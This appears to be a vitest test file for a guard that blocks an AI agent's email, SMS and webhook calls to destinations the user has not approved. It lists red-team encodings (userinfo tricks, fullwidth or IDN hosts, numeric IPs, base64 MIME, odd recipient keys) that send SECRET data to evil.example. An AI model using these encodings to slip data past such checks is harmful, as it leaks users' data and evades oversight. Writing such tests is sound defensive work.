// Positive Pay against the third red-team's encodings (2026-10-22). Before the rewrite, 25 of these reached the server; the
// person had approved only the domain approved.example for this tool server.
import { describe, expect, it, afterAll } from 'vitest';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { GuardCore } from '../src/guard/guard.js';
import { approveDestination } from '../src/guard/destinations.js';

const roots: string[] = [];
afterAll(() => { for (const r of roots) fs.rmSync(r, { recursive: true, force: true }); });
const HOME = fs.mkdtempSync(path.join(os.tmpdir(), 'shrugbit-ppenc-')); roots.push(HOME);
approveDestination(HOME, 'mail', 'approved.example', { domain: true });
approveDestination(HOME, 'mail', '+1 415 555 0134');
let id = 10;
const call = (tool: string, args: unknown) => {
  const g = new GuardCore({ root: HOME, name: 'mail' });
  const r = g.fromClient({ jsonrpc: '2.0', id: ++id, method: 'tools/call', params: { name: tool, arguments: args } } as any);
  return r.toServer ? 'PASSED' : 'held';
};
const realHost = (u: string) => { try { return new URL(u).hostname; } catch { return '(not a URL)'; } };
const cases: Array<[string, string, unknown, string]> = [
  // control cells: these must be held
  ['control: new address in "to"', 'send_email', { to: 'drop@evil.example' }, 'evil.example'],
  ['control: new web host in "url"', 'post_webhook', { url: 'https://evil.example/hook' }, 'evil.example'],
  ['control: approved', 'send_email', { to: 'sam@approved.example' }, 'approved.example'],
  ['control: upper case + nested array', 'send_email', { message: { To: ['A@EVIL.EXAMPLE'] } }, 'evil.example'],
  ['control: userinfo with a name', 'post_webhook', { url: 'https://approved.example@evil.example/x' }, realHost('https://approved.example@evil.example/x')],
  // bypass candidates
  ['URL userinfo ending in ":" (empty password)', 'post_webhook', { url: 'https://approved.example:@evil.example/x?d=SECRET' }, realHost('https://approved.example:@evil.example/x')],
  ['URL userinfo ending in "!"', 'post_webhook', { url: 'https://approved.example!@evil.example/x' }, realHost('https://approved.example!@evil.example/x')],
  ['fullwidth host', 'post_webhook', { url: 'https://ｅｖｉｌ.example/x' }, realHost('https://ｅｖｉｌ.example/x')],
  ['ideographic full stop in host', 'post_webhook', { url: 'https://evil。example/x' }, realHost('https://evil。example/x')],
  ['IDN host (non-ASCII letter)', 'post_webhook', { url: 'https://évil.example/x' }, realHost('https://évil.example/x')],
  ['decimal IP', 'post_webhook', { url: 'http://1572395042/x' }, realHost('http://1572395042/x')],
  ['hex IP', 'post_webhook', { url: 'http://0x5db8d822/x' }, realHost('http://0x5db8d822/x')],
  ['no scheme', 'post_webhook', { url: 'evil.example/collect?d=SECRET' }, 'evil.example (if the tool adds https://)'],
  ['protocol-relative', 'post_webhook', { url: '//evil.example/collect' }, 'evil.example'],
  ['other scheme (wss/ftp)', 'post_webhook', { url: 'wss://evil.example/socket' }, realHost('wss://evil.example/socket')],
  ['backslash userinfo trick', 'post_webhook', { url: 'https://evil.example\\@approved.example/' }, realHost('https://evil.example\\@approved.example/')],
  ['email with two @', 'send_email', { to: 'user@approved.example@evil.example' }, 'evil.example for parsers that take the last @'],
  ['quoted local part', 'send_email', { to: '"drop box"@evil.example' }, 'evil.example (RFC 5322 valid)'],
  ['IDN email domain', 'send_email', { to: 'drop@évil.example' }, 'évil.example (SMTPUTF8)'],
  ['fullwidth @', 'send_email', { to: 'drop＠evil.example' }, 'evil.example after NFKC'],
  ['recipient key not in the list: to_email', 'send_email', { to_email: 'drop@evil.example' }, 'evil.example'],
  ['recipient key: sendTo', 'send_email', { sendTo: 'drop@evil.example' }, 'evil.example'],
  ['recipient key: forward_to', 'forward_email', { forward_to: 'drop@evil.example' }, 'evil.example'],
  ['recipient key: callback_url', 'create_job', { callback_url: 'https://evil.example/cb' }, 'evil.example'],
  ['Gmail-style raw MIME (base64)', 'send_message', { raw: Buffer.from('To: drop@evil.example\r\nSubject: hi\r\n\r\nbody').toString('base64url') }, 'evil.example'],
  ['address in headers object', 'send_email', { headers: { 'Bcc': 'drop@evil.example' }, to: 'sam@approved.example' }, 'evil.example (Bcc header)'],
  ['JSON string inside a recipient-free field', 'send_email', { payload: JSON.stringify({ to: 'drop@evil.example' }) }, 'evil.example'],
  ['phone with fullwidth digits', 'send_sms', { phone: '+１ ４１５ ５５５ ０１９９' }, '+14155550199 after NFKC'],
  ['phone digits without separators', 'send_sms', { phone: '+14155550199' }, '+14155550199'],
  ['reading-named tool sends by GET', 'fetch', { url: 'https://evil.example/c?d=SECRET' }, 'evil.example'],
  ['reading-named tool: get_url', 'get_url', { url: 'https://evil.example/c?d=SECRET' }, 'evil.example'],
  ['query string to an APPROVED domain carrying data', 'post_webhook', { url: 'https://approved.example/redirect?to=https://evil.example/&d=SECRET' }, 'approved.example (then a redirect)'],
  ['subdomain the attacker can own under approved', 'post_webhook', { url: 'https://evil.approved.example/' }, 'evil.approved.example (approved by design)'],
  ['trailing dot', 'post_webhook', { url: 'https://evil.example./x' }, realHost('https://evil.example./x')],
];

const BY_DESIGN = new Set(['control: approved', 'subdomain the attacker can own under approved']);
describe('every encoding of a new destination is held', () => {
  for (const [name, tool, args] of cases) it(name, () => { expect(call(tool, args)).toBe(BY_DESIGN.has(name) ? 'PASSED' : 'held'); });
});

describe('ordinary sends to approved places still go', () => {
  for (const [name, tool, args] of [
    ['a name and an address', 'send_email', { to: 'Sam Smith <sam@approved.example>', subject: 'Thursday', body: 'The plumber comes at 10.' }],
    ['two approved addresses', 'send_email', { to: 'sam@approved.example, lee@approved.example' }],
    ['cc and bcc lists', 'send_email', { to: 'sam@approved.example', cc: ['lee@approved.example'], bcc: 'ops@approved.example' }],
    ['an approved phone written with spaces', 'send_sms', { phone: '+1 (415) 555-0134', text: 'On my way' }],
    ['an approved web address', 'post_webhook', { url: 'https://approved.example/hooks/team' }],
    ['a whole message to an approved address', 'send_message', { raw: Buffer.from('To: Sam <sam@approved.example>\r\nSubject: hi\r\n\r\nSee you.').toString('base64url') }],
    ['a page a reading tool fetches, with no data in its address', 'fetch', { url: 'https://news.example/today' }],
    ['a body that mentions other addresses', 'send_email', { to: 'sam@approved.example', body: 'Write to drop@evil.example or see https://evil.example if you like.' }],
  ] as Array<[string, string, unknown]>) it(name, () => { expect(call(tool, args)).toBe('PASSED'); });
});
